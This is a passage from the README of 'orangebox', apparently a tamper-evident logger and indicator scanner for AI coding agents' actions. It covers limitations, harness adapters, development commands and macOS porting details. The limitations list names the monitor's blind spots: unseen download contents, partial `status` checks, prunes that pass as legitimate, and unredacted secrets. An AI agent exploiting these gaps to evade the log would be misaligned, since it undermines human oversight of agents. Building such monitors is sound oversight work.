  log, not on the desktop. Configure the webhook if alerts matter.
- **Secrets are in the log unless you turn redaction on,** and redaction
  knows only common forms. The log holds whatever the agent's commands,
  prompts and file writes held, and group `orangebox` can read it. See
  [Secrets in the log](#secrets-in-the-log).
- **The content of downloaded files is unseen.** orangebox knows that a
  downloaded file was run, not what it contained.
- **`status` is a quick check.** It checks only the newest 1,000 entries;
  `verify` checks everything.
- **Retention is trusted.** A prune by someone holding the current key
  state looks the same as a legitimate one. Compare where `verify` says the
  history starts with your `retention_days`.
- **A log that lost its key chains cannot verify again.** If every segment
  of the log, or every readable segment header, is deleted, the daemon
  raises `log-chains-lost` at every start, `verify` fails, and the way out
  is a new log and a new `init`.
- **Linux with systemd, and macOS.** No other system, and on macOS no
  signed installer and no suspend entry before a sleep (see
  [macOS](#macos)).

## Adding a harness

Claude Code, Codex, Gemini CLI and OpenCode have adapters. Any other program that can
run a command for each event can send its events with
`orangebox hook --harness <name>`, and
anything that can write to a Unix socket can speak the intake protocol
directly. Events from a harness without an adapter are recorded and scanned
for indicators; an adapter normalizes them for the full analysis. The
contract is in [docs/protocol.md](docs/protocol.md).

## Developing

`make build` builds both binaries into `bin/`. `make check` runs gofmt,
`go vet`, golangci-lint and the test suite with `-short`, which leaves out
the load tests. `make test-load` runs everything, the load tests included;
they write gigabytes to the temporary directory, so point `TMPDIR` at a
disk, not at a `/tmp` held in memory:

```sh
make check
mkdir -p "$HOME/.cache/orangebox-test"
TMPDIR="$HOME/.cache/orangebox-test" make test-load
```

### The macOS files

What differs between the two systems is in files named `_linux.go` and
`_darwin.go`, and the rest is shared. Logic that does not need a Mac to
run is in files without a system in their name, so that `make check` on
Linux tests it: the `launchctl` command lines, the `osascript` arguments,
the clock comparison, the ownership check, and the macOS recipes of
`make install`, which the packaging tests run into a staging directory on
either system. `make check` also vets the tree for macOS on both of its
architectures. No cgo is used, so the tree cross-compiles.

| Part | Linux | macOS |
|---|---|---|
| Exclusive rename and sync of a segment | `renameat2`, `fdatasync` | `internal/store/segment_darwin.go`: `renameatx_np` and `F_FULLFSYNC` |
| The process behind a connection | `SO_PEERCRED` | `internal/daemon/peer_darwin.go`: `LOCAL_PEERCRED` and `LOCAL_PEERPID` |
| Suspend and resume entries | logind, with a delay lock | `internal/daemon/clocksleep.go`: a `resume` entry read off the clocks after the wake; IOKit, which announces sleep, needs C |
| Desktop notifications | the freedesktop service | `internal/notify/osascript.go`: `osascript`, with the text as arguments |
| The service manager, for `init` and `rekey` | `systemctl`, `usermod` | `internal/cli/launchd.go` and `sys_darwin.go`: `launchctl`, `dseditgroup` |
| The pid of the running daemon, for `rekey --no-systemd` | `/proc/locks` | none: macOS does not tell who holds a lock, and `rekey` goes through launchd |
| The state directory as root reads it | `/proc/self/fd`, the open directory itself | `internal/cli/sys_darwin.go`: its name, once nobody but root can replace it and it still is the directory opened |
| Default paths | `internal/config/paths_linux.go`, `internal/harness/paths_linux.go` | the `_darwin.go` files beside them |
| Install | units, sysusers, tmpfiles, the Arch package | `packaging/macos/`: two launchd jobs, an account script, `install.mk` |
| Sockets handed over by the service manager | systemd socket units | none: `launch_activate_socket` needs C, so the daemon creates its sockets |

`scripts/macos-smoke.sh` installs, records, verifies, changes the key and
uninstalls on a Mac, and the `macos` job of the CI workflow runs it on a
runner. It refuses a Mac that already has a log.

## Reporting a vulnerability

Privately, please: see [SECURITY.md](SECURITY.md).

## License

Apache-2.0. See [LICENSE](LICENSE).
